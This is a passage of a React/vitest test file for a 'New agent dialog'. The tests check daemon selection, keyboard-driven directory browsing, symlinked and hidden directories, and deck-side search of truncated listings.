import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import { approvedProjectTrust } from "../test/projectTrust";
import { createFixtureSnapshot, createFixtureStartedAgent } from "../data/fixture";
import type { AgentSession, ConnectionView, DeckAction, DeckActionResult, DeckDirectoryListing, DeckListingOptions, DeckSnapshot, NewAgentOptions, NewAgentOrchestrations } from "../types";
import { LaunchCleanupError } from "../lib/actionError";
import { fixtureSubstrateApi } from "../lib/substrate";
import { APPROVE_AND_START, approveShownReview, shownReviewToken, CHANGED_SINCE_APPROVAL, NO_REVIEW_OPEN, NOT_APPROVED_BEFORE, REVIEW_FIRST, TRUST_TEXT_CHANGED_NOTICE, TRUST_TITLE, type ProjectTrust, type ProjectTrustTarget } from "../lib/projectTrust";
import { VOICE_ACTIONS, type NewAgentVoiceChannel } from "../lib/voiceActions";
import type { NewAgentDraft } from "../lib/newAgentDraft";
import { NewAgentDialog, RUN_IN_NOT_OFFERED, START_GUIDE_OPEN, START_OPTIONS_PENDING, DECK_SEARCH_DEBOUNCE_MS, SEARCH_TRUNCATED, TRUNCATED_NO_SEARCH, TRUNCATED_SEARCHABLE, DRAFT_DIRECTORY_GONE, DRAFT_MODE_GONE, DRAFT_RESTORED, draftDeckGone, draftOtherDeck, type NewAgentRuntime } from "./NewAgentDialog";

const LOCAL = "deck-000000000000aaaa";
const REMOTE = "deck-000000000000bbbb";

function deck(deckId: string, patch: Partial<ConnectionView> = {}, agents: AgentSession[] = []): DeckSnapshot {
  return { ...createFixtureSnapshot("connected"), agents, connection: { status: "connected", deckId, socketPath: `dev@${deckId}`, deckKind: "remote", ...patch } };
}

/**
 * A deck's tree, as the fake deck answers it. HOME's parent is deliberately a
 * path no trimming of HOME produces, so "up" can be seen to send the reply's
 * `parent` rather than a string the dialog built.
 */
const TREE: Record<string, Extract<DeckDirectoryListing, { kind: "listing" }>> = {
  "": {
    kind: "listing",
    path: "/home/dev",
    displayPath: "/home/dev",
    parent: "/canonical-parent-of-home",
    entries: [
      { path: "/home/dev/Alpha-project", displayName: "Alpha-project", isProject: true },
      { path: "/home/dev/beta", displayName: "beta", isProject: false },
    ],
    truncated: false,
  },
  "/home/dev": undefined as never,
  "/home/dev/beta": { kind: "listing", path: "/home/dev/beta", displayPath: "/home/dev/beta", parent: "/home/dev", entries: [{ path: "/home/dev/beta/leaf", displayName: "leaf", isProject: false }], truncated: false },
  "/home/dev/Alpha-project": { kind: "listing", path: "/home/dev/Alpha-project", displayPath: "/home/dev/Alpha-project", parent: "/home/dev", entries: [], truncated: false },
  "/home/dev/beta/leaf": { kind: "listing", path: "/home/dev/beta/leaf", displayPath: "/home/dev/beta/leaf", parent: "/home/dev/beta", entries: [], truncated: false },
  "/canonical-parent-of-home": { kind: "listing", path: "/canonical-parent-of-home", displayPath: "/canonical-parent-of-home", entries: [{ path: "/home/dev", displayName: "dev", isProject: false }], truncated: false },
  "/typed/link/": { kind: "listing", path: "/real/target", displayPath: "/real/target", parent: "/real", entries: [], truncated: false },
};
TREE["/home/dev"] = TREE[""];

const DECK_OPTIONS: NewAgentOptions = {
  kind: "deck",
  agents: [
    { id: "claude", displayName: "ClaudeCode", defaultCommand: "claude" },
    { id: "pi", displayName: "Pi", defaultCommand: "pi --thinking" },
  ],
  authoringKinds: [],
};

function fakeRuntime(overrides: Partial<NewAgentRuntime> = {}) {
  const runtime = {
    fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE, { status: "disconnected" })],
    runAction: vi.fn(async () => ({ ok: true, agentId: "7" })),
    clearError: vi.fn(),
    ...approvedProjectTrust(),
    listDirectories: vi.fn(async (_deckId: string, path?: string): Promise<DeckDirectoryListing> => {
      const listing = TREE[path ?? ""];
      if (!listing) throw new Error("daemon returned error: unresolved: that path did not resolve to a readable directory on this daemon");
      return structuredClone(listing);
    }),
    newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => structuredClone(DECK_OPTIONS)),
    ...overrides,
  };
  return runtime;
}

type FakeRuntime = ReturnType<typeof fakeRuntime>;

function renderDialog(runtime: FakeRuntime, props: { initialDeckId?: string; appearTimeoutMs?: number; draft?: NewAgentDraft } = {}) {
  const onClose = vi.fn();
  const onAppeared = vi.fn();
  const onNotAppeared = vi.fn();
  const element = (current: FakeRuntime) => <NewAgentDialog runtime={current} onClose={onClose} onAppeared={onAppeared} onNotAppeared={onNotAppeared} {...props} />;
  const utils = render(element(runtime));
  return { ...utils, onClose, onAppeared, onNotAppeared, rerenderWith: (next: FakeRuntime) => utils.rerender(element(next)) };
}

const deckList = () => screen.getByTestId("new-agent-deck-list");
const directoryList = () => screen.getByTestId("new-agent-directory-list");
const activeRow = () => directoryList().querySelector("[aria-selected='true']")?.getAttribute("data-path");
/**
 * Waits until the browser SHOWS `path`. Retrying the text, not just the
 * lookup, is the point: after a keystroke the element is already on screen
 * showing the directory it left, so `findByTestId` resolved at once and its
 * one text check raced the listing reply's render — red in CI on PR #1435, and
 * twice in 32 runs of this file under load. Exact, not `toHaveTextContent`'s
 * substring match, which would take `/home/dev/beta` as showing `/home/dev`.
 */
const currentPath = (path: string) => waitFor(() => expect(screen.getByTestId("new-agent-current-path").textContent).toBe(path));

/**
 * The only eligible deck is chosen on open, so its home is listed without a
 * key; browse into a directory with no subdirectories and use it.
 */
async function reachForm() {
  await currentPath("/home/dev");
  fireEvent.keyDown(directoryList(), { key: "j" });
  fireEvent.keyDown(directoryList(), { key: "Enter" });
  await currentPath("/home/dev/beta");
  fireEvent.keyDown(directoryList(), { key: "Enter" });
  await currentPath("/home/dev/beta/leaf");
  fireEvent.keyDown(directoryList(), { key: "Enter" });
  await waitFor(() => expect(screen.getByTestId("new-agent-name")).toBeEnabled());
}

describe("New agent dialog — one surface (PRD #1223, the voice-first redesign)", () => {
  /**
   * Scenario: open the dialog over a fleet with one eligible deck. Every
   * control is on screen at once — the daemon field, the directory browser, and
   * Mode, Name, Command and Start — with no Next, no Back and no step to
   * pass. The deck is chosen already and its home is listed without a key;
   * the form's fields wait, disabled, until a directory is chosen.
   */
  it("mounts every control at once, and the form waits for a directory", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);

    expect(deckList()).toBeVisible();
    expect(screen.getByTestId("new-agent-directory-panel")).toBeVisible();
    expect(screen.getByTestId("new-agent-form")).toBeVisible();
    for (const id of ["new-agent-mode-none", "new-agent-name", "new-agent-command", "new-agent-start"]) {
      expect(screen.getByTestId(id)).toBeDisabled();
    }
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("No directory chosen yet");
    const flow = screen.getByTestId("new-agent-dialog");
    expect(flow).not.toHaveAttribute("data-step");
    expect(within(flow).queryByRole("button", { name: /^(next|back)$/i })).toBeNull();
    expect(screen.queryByTestId("new-agent-deck-next")).toBeNull();

    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
    expect(runtime.newAgentOptions).toHaveBeenCalledWith(LOCAL);

    fireEvent.keyDown(directoryList(), { key: " " });
    for (const id of ["new-agent-mode-none", "new-agent-name", "new-agent-command", "new-agent-start"]) {
      expect(screen.getByTestId(id)).toBeEnabled();
    }
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("/home/dev");
  });

  /**
   * Scenario: open the dialog over two eligible decks. Nothing is chosen for
   * the user, nothing is listed, the directory panel says to choose a daemon
   * first, and focus is on the daemon field — the first control left unsatisfied.
   */
  it("focuses the daemon field and lists nothing while no deck is chosen", async () => {
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE)] });
    renderDialog(runtime);

    await waitFor(() => expect(deckList()).toHaveFocus());
    expect(screen.getByTestId("new-agent-directory-idle")).toHaveTextContent("Choose a daemon");
    expect(screen.queryByTestId("new-agent-directory-list")).toBeNull();
    expect(runtime.listDirectories).not.toHaveBeenCalled();
    expect(runtime.newAgentOptions).not.toHaveBeenCalled();
  });

  /**
   * Scenario: the focus order, as the wizard's steps had it. With the daemon
   * preselected, focus opens on the directory browser; confirming a directory
   * moves it to Name. The tab stops run deck → directory → Mode → Name →
   * Command → Start in document order — no Agent picker (PRD #1223 removed it
   * from both clients).
   */
  it("moves focus deck → browser → form, and tabs through them in that order", async () => {
    renderDialog(fakeRuntime());
    await currentPath("/home/dev");
    await waitFor(() => expect(directoryList()).toHaveFocus());

    fireEvent.keyDown(directoryList(), { key: " " });
    await waitFor(() => expect(screen.getByTestId("new-agent-name")).toHaveFocus());

    const flow = screen.getByTestId("new-agent-dialog");
    const stops = Array.from(flow.querySelectorAll<HTMLElement>("button, input, select, [tabindex='0']"))
      .filter((element) => !element.hasAttribute("disabled") && element.getAttribute("aria-label") !== "Close new agent")
      .map((element) => element.getAttribute("data-testid"));
    expect(stops).toEqual([
      "new-agent-deck-list",
      "new-agent-filter",
      "new-agent-directory-list",
      "new-agent-use-directory",
      "new-agent-mode-none",
      "new-agent-name",
      "new-agent-command",
      "new-agent-discard",
      "new-agent-start",
    ]);
  });

  /**
   * Scenario: choose the local deck, use its home, type a Name — then choose
   * the other deck. What hung off the first deck goes: the chosen directory,
   * its listing and its options, and the new deck is asked for its own. The
   * typed Name is kept, because it was the user's.
   */
  it("re-derives the directory and the options from a newly chosen deck, keeping a typed Name", async () => {
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE)] });
    renderDialog(runtime, { initialDeckId: LOCAL });
    await currentPath("/home/dev");
    fireEvent.keyDown(directoryList(), { key: " " });
    await waitFor(() => expect(screen.getByTestId("new-agent-name")).toBeEnabled());
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "mine" } });

    fireEvent.click(deckList().querySelector(`[data-deck-id="${REMOTE}"]`)!);

    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("No directory chosen yet");
    expect(screen.getByTestId("new-agent-name")).toBeDisabled();
    expect(screen.getByTestId("new-agent-name")).toHaveValue("mine");
    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenLastCalledWith(REMOTE, undefined);
    expect(runtime.newAgentOptions).toHaveBeenLastCalledWith(REMOTE);
    expect(screen.getByTestId("new-agent-chosen-deck")).toHaveTextContent(`dev@${REMOTE}`);
    expect(deckList().querySelector("[data-chosen='true']")).toHaveAttribute("data-deck-id", REMOTE);
  });

  /**
   * Scenario: with the daemon preselected and listed, press Enter on the daemon
   * field — the wizard's one keystroke. The deck is already chosen, so nothing
   * is asked again: focus just moves on to the browser.
   */
  it("treats Enter on the already chosen deck as moving on, not as a new choice", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);
    await currentPath("/home/dev");
    deckList().focus();

    fireEvent.keyDown(deckList(), { key: "Enter" });

    await waitFor(() => expect(directoryList()).toHaveFocus());
    expect(runtime.listDirectories).toHaveBeenCalledTimes(1);
    expect(runtime.newAgentOptions).toHaveBeenCalledTimes(1);
  });
});

describe("New agent dialog — closing (PRD #1223 U2)", () => {
  /**
   * Scenario: the dialog has no Cancel button — the header's X is the one
   * close control, as on every other sheet here — and the X, Esc and a
   * backdrop click each close it.
   */
  it("has no Cancel and closes by the X, Esc and the backdrop", async () => {
    const runtime = fakeRuntime();
    const { onClose } = renderDialog(runtime);
    expect(within(screen.getByTestId("new-agent-dialog")).queryByRole("button", { name: /cancel/i })).toBeNull();

    fireEvent.click(screen.getByRole("button", { name: "Close new agent" }));
    fireEvent.keyDown(screen.getByTestId("new-agent-dialog"), { key: "Escape" });
    fireEvent.mouseDown(screen.getByTestId("new-agent-backdrop"));
    expect(onClose).toHaveBeenCalledTimes(3);
  });

  /**
   * Scenario: `q` closes the dialog only from the directory browser, as the
   * TUI picker's does. Typed into Name, Command or the filter it is a letter,
   * and nothing closes.
   */
  it("closes on q only while focus is in the directory browser", async () => {
    const runtime = fakeRuntime();
    const { onClose } = renderDialog(runtime);
    await reachForm();

    for (const id of ["new-agent-name", "new-agent-command", "new-agent-filter"]) {
      fireEvent.keyDown(screen.getByTestId(id), { key: "q" });
    }
    expect(onClose).not.toHaveBeenCalled();

    fireEvent.keyDown(directoryList(), { key: "q" });
    expect(onClose).toHaveBeenCalledTimes(1);
  });
});

describe("New agent dialog — deck field (PRD #1223 M4)", () => {
  /**
   * Scenario (PR #1451 round 3, change 6): open the flow over a fleet of four
   * decks — one connected, one disconnected with its own message, one still
   * waiting to report and one refused as older than this app. Only the
   * connected deck is listed; the other three are not in the dialog at all,
   * and none of their explanations or buttons appear in it.
   */
  it("lists only the decks that can take a spawn, with no explanation for the others", async () => {
    const runtime = fakeRuntime({
      fleet: [
        deck(LOCAL, { deckKind: "local" }),
        deck(REMOTE, { status: "disconnected", message: "ssh: connect to host build-box port 22: Connection refused" }),
        deck("deck-000000000000cccc", { status: "loading", pending: true }),
        deck("deck-000000000000dddd", {
          status: "error",
          daemonDetected: true,
          buildStampMismatchOnly: true,
          message: "This daemon is older than this app. The app has not connected, because it could misread some of what this daemon reports. Update the daemon to this app's version.",
        }),
      ],
    });
    renderDialog(runtime);
    await currentPath("/home/dev");

    const options = within(deckList()).getAllByRole("option");
    expect(options.map((option) => option.getAttribute("data-deck-id"))).toEqual([LOCAL]);
    expect(options[0]).not.toHaveAttribute("aria-disabled");
    const dialog = screen.getByTestId("new-agent-dialog");
    expect(dialog.querySelector(".new-agent-row-reason")).toBeNull();
    expect(dialog).not.toHaveTextContent(/older than this app|Connection refused|not reported yet|Update the daemon/);
    expect(within(dialog).queryByRole("button", { name: /connect anyway|reconnect|replace daemon/i })).toBeNull();
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
  });

  /**
   * Scenario (PR #1451 round 3, change 6): open the flow when no deck can take
   * a spawn — one disconnected, one refused as older than this app. The deck
   * field says so in one short line instead of an empty list, nothing is
   * listed or asked for, and Start stays disabled.
   */
  it("says in one line that no deck can take a new agent, and offers no Start", async () => {
    const runtime = fakeRuntime({
      fleet: [
        deck(LOCAL, { deckKind: "local", status: "disconnected" }),
        deck(REMOTE, { status: "error", daemonDetected: true, message: "This daemon is older than this app, and the two cannot work together. Update the daemon to this app's version." }),
      ],
    });
    renderDialog(runtime);

    const none = await screen.findByTestId("new-agent-no-deck");
    expect(none).toHaveTextContent("No daemon can take a new agent now.");
    expect(screen.queryByRole("option")).toBeNull();
    expect(screen.getByTestId("new-agent-dialog")).not.toHaveTextContent(/older than this app|No daemon is configured/);
    expect(screen.getByTestId("new-agent-start")).toBeDisabled();
    expect(runtime.listDirectories).not.toHaveBeenCalled();
    expect(runtime.newAgentOptions).not.toHaveBeenCalled();
  });

  /**
   * Scenario: a fleet with no deck at all still says that none is configured —
   * the "none can take one" line is for decks that exist but cannot.
   */
  it("still says no deck is configured when the fleet has none", () => {
    renderDialog(fakeRuntime({ fleet: [] }));

    expect(screen.getByTestId("new-agent-no-deck")).toHaveTextContent("No daemon is configured.");
  });

  /**
   * Scenario: with exactly one deck able to take a spawn, the field opens with
   * it chosen, and THAT deck is asked for its home directory — no key pressed.
   */
  it("chooses the only eligible deck on open and lists its home", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);

    expect(within(deckList()).getAllByRole("option")[0]).toHaveAttribute("aria-selected", "true");
    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
  });

  /**
   * Scenario: two decks can take a spawn and the flow was opened from the
   * remote one's header. That deck is chosen and its home listed.
   */
  it("chooses the daemon the flow was opened from", async () => {
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE)] });
    renderDialog(runtime, { initialDeckId: REMOTE });

    expect(deckList().querySelector("[aria-selected='true']")).toHaveAttribute("data-deck-id", REMOTE);
    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenCalledWith(REMOTE, undefined);
    expect(screen.getByTestId("new-agent-chosen-deck")).toHaveTextContent(`dev@${REMOTE}`);
  });

  /**
   * Scenario: two decks can take a spawn and a disconnected one sits between
   * them in the fleet. Nothing is preselected; `j` moves to the first eligible
   * deck and again to the second — the disconnected one is not listed — and
   * Enter chooses the daemon the cursor is on; moving the cursor alone chooses
   * nothing.
   */
  it("preselects nothing between two eligible decks and moves between them", async () => {
    const third = "deck-000000000000eeee";
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE, { status: "disconnected" }), deck(third)] });
    renderDialog(runtime);

    expect(deckList().querySelector("[aria-selected='true']")).toBeNull();
    fireEvent.keyDown(deckList(), { key: "j" });
    expect(deckList().querySelector("[aria-selected='true']")).toHaveAttribute("data-deck-id", LOCAL);
    fireEvent.keyDown(deckList(), { key: "ArrowDown" });
    expect(deckList().querySelector("[aria-selected='true']")).toHaveAttribute("data-deck-id", third);
    expect(runtime.listDirectories).not.toHaveBeenCalled();
    fireEvent.keyDown(deckList(), { key: "Enter" });

    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenCalledWith(third, undefined);
    await waitFor(() => expect(directoryList()).toHaveFocus());
  });

  /**
   * Scenario: while the daemon field is focused, its highlighted remote daemon
   * disconnects and disappears from the usable list. The highlight moves to
   * the remaining visible daemon, and Enter chooses that daemon's directory.
   */
  it("moves the highlight to a visible daemon when the highlighted one disconnects", async () => {
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE)] });
    const { rerenderWith } = renderDialog(runtime);
    await waitFor(() => expect(deckList()).toHaveFocus());
    fireEvent.keyDown(deckList(), { key: "j" });
    fireEvent.keyDown(deckList(), { key: "ArrowDown" });
    expect(deckList().querySelector("[aria-selected='true']")).toHaveAttribute("data-deck-id", REMOTE);

    rerenderWith({ ...runtime, fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE, { status: "disconnected" })] });
    expect(within(deckList()).getAllByRole("option")).toHaveLength(1);
    await waitFor(() => expect(deckList().querySelector("[aria-selected='true']")).toHaveAttribute("data-deck-id", LOCAL));
    fireEvent.keyDown(deckList(), { key: "Enter" });

    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
    expect(runtime.listDirectories).not.toHaveBeenCalledWith(REMOTE, undefined);
  });
});

describe("New agent dialog — directory browser (PRD #1223 M4)", () => {
  /**
   * Scenario: a directory whose name is longer than the 128 characters a row
   * shows (issue #1494). Its row carries the whole name as a tooltip, so a
   * name cut short on screen can still be read in full.
   */
  it("keeps a directory's whole name in its tooltip, past the shown name's limit", async () => {
    const long = `${"long-directory-name-".repeat(7)}end`;
    expect(long.length).toBeGreaterThan(128);
    const runtime = fakeRuntime({
      listDirectories: vi.fn(async (): Promise<DeckDirectoryListing> => ({
        kind: "listing",
        path: "/home/dev",
        displayPath: "/home/dev",
        entries: [{ path: `/home/dev/${long}`, displayName: long, isProject: false }],
        truncated: false,
      })),
    });
    renderDialog(runtime);
    await currentPath("/home/dev");
    const name = directoryList().querySelector<HTMLElement>(`[data-path='/home/dev/${long}'] .new-agent-row-name`)!;
    expect(name.textContent!.length).toBeLessThan(long.length);
    expect(name.title).toBe(long);
  });

  /**
   * Scenario: browse with the TUI picker's keys. The home listing opens with
   * the cursor on its first subdirectory, the project marked; `j` moves to
   * `beta` and Enter lists it by the path the daemon gave. Left goes up by the
   * reply's `parent` and lands the cursor back on `beta`; Backspace goes up
   * again by home's `parent` — a path no trimming of home produces. Space then
   * uses that directory, and the form names it after its last component.
   */
  it("moves, enters, goes up through the reply's parent, and confirms with Space", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);
    await currentPath("/home/dev");

    expect(activeRow()).toBe("/home/dev/Alpha-project");
    expect(within(directoryList()).getAllByTestId("new-agent-project-mark")).toHaveLength(1);
    fireEvent.keyDown(directoryList(), { key: "j" });
    expect(activeRow()).toBe("/home/dev/beta");
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await currentPath("/home/dev/beta");
    expect(runtime.listDirectories).toHaveBeenLastCalledWith(LOCAL, "/home/dev/beta");

    fireEvent.keyDown(directoryList(), { key: "ArrowLeft" });
    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenLastCalledWith(LOCAL, "/home/dev");
    expect(activeRow()).toBe("/home/dev/beta");

    fireEvent.keyDown(directoryList(), { key: "Backspace" });
    await currentPath("/canonical-parent-of-home");
    expect(runtime.listDirectories).toHaveBeenLastCalledWith(LOCAL, "/canonical-parent-of-home");

    fireEvent.keyDown(directoryList(), { key: " " });
    expect(await screen.findByTestId("new-agent-dir")).toHaveTextContent("/canonical-parent-of-home");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("canonical-parent-of-home");
  });

  /**
   * Scenario: enter a directory that has no subdirectories and press Enter.
   * That directory is confirmed — the form opens on it and asks the daemon for
   * its options — rather than Enter doing nothing.
   */
  it("confirms a directory with no subdirectories on Enter", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);
    await reachForm();

    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("/home/dev/beta/leaf");
    expect(runtime.newAgentOptions).toHaveBeenCalledWith(LOCAL);
  });

  /**
   * Scenario: press `/` in the listing, which puts the caret in the filter;
   * typing `ALP` leaves `..` and the one matching directory. Escape in the
   * filter clears it and returns to the listing without closing the dialog.
   */
  it("filters with / and clears the filter on Escape without closing", async () => {
    const runtime = fakeRuntime();
    const { onClose } = renderDialog(runtime);
    await currentPath("/home/dev");

    fireEvent.keyDown(directoryList(), { key: "/" });
    const filter = screen.getByTestId("new-agent-filter");
    expect(filter).toHaveFocus();
    fireEvent.change(filter, { target: { value: "ALP" } });
    expect(within(directoryList()).getAllByRole("option").map((row) => row.getAttribute("data-path"))).toEqual(["/canonical-parent-of-home", "/home/dev/Alpha-project"]);

    fireEvent.keyDown(filter, { key: "Escape" });
    expect(filter).toHaveValue("");
    expect(within(directoryList()).getAllByRole("option")).toHaveLength(3);
    expect(directoryList()).toHaveFocus();
    expect(onClose).not.toHaveBeenCalled();
  });

  /** Scenario: a listing the daemon cut short says so. */
  it("shows that a truncated listing is incomplete", async () => {
    const runtime = fakeRuntime({
      listDirectories: vi.fn(async (): Promise<DeckDirectoryListing> => ({ ...structuredClone(TREE[""]), truncated: true })),
    });
    renderDialog(runtime);

    expect(await screen.findByTestId("new-agent-truncated")).toBeVisible();
  });

  /**
   * Scenario (PRD #1223 U1): the directory browser has no typed-path field, and a
   * truncated listing's hint does not tell the user to type one.
   */
  it("offers no typed path, and a truncated listing does not suggest one", async () => {
    const runtime = fakeRuntime({
      listDirectories: vi.fn(async (): Promise<DeckDirectoryListing> => ({ ...structuredClone(TREE[""]), truncated: true })),
    });
    renderDialog(runtime);

    const hint = await screen.findByTestId("new-agent-truncated");
    expect(hint.textContent ?? "").not.toMatch(/type/i);
    expect(screen.queryByTestId("new-agent-path")).toBeNull();
    expect(screen.queryByRole("textbox", { name: "Path" })).toBeNull();
  });
});

describe("New agent dialog — hidden, symlinked and past-the-cap directories (issue #1240)", () => {
  /** HOME as a deck at this build answers it: a symlinked entry among the real ones, a hidden one only when asked for. */
  const widenedHome = (options?: DeckListingOptions): DeckDirectoryListing => {
    const home = structuredClone(TREE[""]);
    if (home.kind !== "listing") throw new Error("fixture");
    const entries = [...home.entries];
    if (options?.includeHidden) entries.unshift({ path: "/home/dev/.config", displayName: ".config", isProject: false });
    if (options?.includeSymlinks) entries.push({ path: "/elsewhere/work", displayName: "linked-work", isProject: false, isSymlink: true });
    return { ...home, entries };
  };
  const optionsRuntime = () => fakeRuntime({
    fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true }), deck(REMOTE, { status: "disconnected" })],
    listDirectories: vi.fn(async (_deckId: string, path?: string, options?: DeckListingOptions): Promise<DeckDirectoryListing> => {
      if (path === undefined || path === "/home/dev") return widenedHome(options);
      if (path === "/elsewhere/work") return { kind: "listing", path, displayPath: path, parent: "/elsewhere", entries: [], truncated: false };
      const listing = TREE[path];
      if (!listing) throw new Error("daemon returned error: unresolved: that path did not resolve to a readable directory on this daemon");
      return structuredClone(listing);
    }),
  });
  const rowPaths = () => within(directoryList()).getAllByRole("option").map((row) => row.getAttribute("data-path"));

  /**
   * Scenario: on a deck that honours listing options, the browser asks for
   * symlinked directories from the first listing, and a symlink shows as a
   * `link` row whose path is where it leads; opening it lists that target.
   */
  it("lists a symlinked directory as a link row that opens its target", async () => {
    const runtime = optionsRuntime();
    renderDialog(runtime);
    await currentPath("/home/dev");

    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined, { includeSymlinks: true });
    const link = within(directoryList()).getByText("linked-work").closest("[role='option']") as HTMLElement;
    expect(link).toHaveAttribute("data-path", "/elsewhere/work");
    expect(within(link).getByTestId("new-agent-link-mark")).toHaveTextContent("link");
    expect(screen.getAllByTestId("new-agent-link-mark")).toHaveLength(1);

    fireEvent.click(link);
    await currentPath("/elsewhere/work");
    expect(runtime.listDirectories).toHaveBeenLastCalledWith(LOCAL, "/elsewhere/work", { includeSymlinks: true });
  });

  /**
   * Scenario: Show hidden lists the directory again with `.`-named
   * directories, and turning it off (here with the list's `.` key) lists it
   * without them again.
   */
  it("shows hidden directories when Show hidden is on, by click or by the . key", async () => {
    const runtime = optionsRuntime();
    renderDialog(runtime);
    await currentPath("/home/dev");
    expect(rowPaths()).not.toContain("/home/dev/.config");

    fireEvent.click(screen.getByTestId("new-agent-show-hidden"));
    await waitFor(() => expect(rowPaths()).toContain("/home/dev/.config"));
    expect(screen.getByTestId("new-agent-show-hidden")).toBeChecked();
    expect(runtime.listDirectories).toHaveBeenLastCalledWith(LOCAL, "/home/dev", { includeSymlinks: true, includeHidden: true });

    fireEvent.keyDown(directoryList(), { key: "." });
    await waitFor(() => expect(rowPaths()).not.toContain("/home/dev/.config"));
    expect(screen.getByTestId("new-agent-show-hidden")).not.toBeChecked();
    expect(runtime.listDirectories).toHaveBeenLastCalledWith(LOCAL, "/home/dev", { includeSymlinks: true });
  });

  /**
   * Scenario: a deck without listing options is browsed as PRD #1223 did —
   * no Show hidden control, no options sent, `.` does nothing, and a
   * truncated listing's filter stays on this side with the old hint.
   */
  it("offers none of it on a deck that does not honour listing options", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    try {
      const runtime = fakeRuntime({
        listDirectories: vi.fn(async (): Promise<DeckDirectoryListing> => ({ ...structuredClone(TREE[""]), truncated: true })),
      });
      renderDialog(runtime);
      await currentPath("/home/dev");

      expect(screen.queryByTestId("new-agent-show-hidden")).toBeNull();
      expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
      expect(screen.getByTestId("new-agent-truncated")).toHaveTextContent(TRUNCATED_NO_SEARCH);
      fireEvent.keyDown(directoryList(), { key: "." });
      fireEvent.change(screen.getByTestId("new-agent-filter"), { target: { value: "zulu" } });
      await act(async () => {
        await vi.advanceTimersByTimeAsync(DECK_SEARCH_DEBOUNCE_MS * 4);
      });
      expect(runtime.listDirectories).toHaveBeenCalledTimes(1);
    } finally {
      vi.useRealTimers();
    }
  });

  /**
   * Scenario: the deck's cap truncated HOME, and the directory wanted sorts
   * past it. The hint says a filter searches the deck; typing one asks the
   * deck — once typing pauses — to search HOME with that filter before its
   * cap, and the directory it finds can be opened. A search the deck's cap
   * truncates again says to narrow the filter.
   */
  it("searches the deck with the filter when its cap truncated the listing", async () => {
    const search = vi.fn(async (_deckId: string, path?: string, options?: DeckListingOptions): Promise<DeckDirectoryListing> => {
      const home = { ...structuredClone(TREE[""]), truncated: true } as DeckDirectoryListing;
      if (path === "/zulu") return { kind: "listing", path, displayPath: path, parent: "/", entries: [], truncated: false };
      if (!options?.filter) return home;
      if (options.filter === "zu") {
        return { kind: "listing", path: "/home/dev", displayPath: "/home/dev", parent: "/canonical-parent-of-home", entries: [{ path: "/home/dev/zulu-a", displayName: "zulu-a", isProject: false }], truncated: true };
      }
      return { kind: "listing", path: "/home/dev", displayPath: "/home/dev", parent: "/canonical-parent-of-home", entries: [{ path: "/zulu", displayName: "zulu-target", isProject: false }], truncated: false };
    });
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true })], listDirectories: search });
    renderDialog(runtime);
    await currentPath("/home/dev");
    expect(screen.getByTestId("new-agent-truncated")).toHaveTextContent(TRUNCATED_SEARCHABLE);

    fireEvent.change(screen.getByTestId("new-agent-filter"), { target: { value: "zu" } });
    expect(await screen.findByTestId("new-agent-searching")).toBeVisible();
    await waitFor(() => expect(rowPaths()).toContain("/home/dev/zulu-a"));
    expect(search).toHaveBeenLastCalledWith(LOCAL, "/home/dev", { includeSymlinks: true, filter: "zu" });
    expect(screen.getByTestId("new-agent-truncated")).toHaveTextContent(SEARCH_TRUNCATED);

    fireEvent.change(screen.getByTestId("new-agent-filter"), { target: { value: "zulu-t" } });
    await waitFor(() => expect(rowPaths()).toEqual(["/canonical-parent-of-home", "/zulu"]));
    expect(search).toHaveBeenLastCalledWith(LOCAL, "/home/dev", { includeSymlinks: true, filter: "zulu-t" });
    expect(screen.queryByTestId("new-agent-truncated")).toBeNull();
    expect(screen.queryByTestId("new-agent-searching")).toBeNull();

    fireEvent.click(within(directoryList()).getByText("zulu-target"));
    await currentPath("/zulu");
  });

  /** A truncated HOME whose deck-side search finds `zulu-target` for any filter, honouring Show hidden. */
  const truncatedHome = (overrides: { onSearch?: (options: DeckListingOptions) => Promise<DeckDirectoryListing> } = {}) =>
    vi.fn(async (_deckId: string, _path?: string, options?: DeckListingOptions): Promise<DeckDirectoryListing> => {
      if (!options?.filter) return { ...structuredClone(TREE[""]), truncated: true } as DeckDirectoryListing;
      if (overrides.onSearch) return overrides.onSearch(options);
      const entries = [{ path: "/zulu", displayName: "zulu-target", isProject: false }];
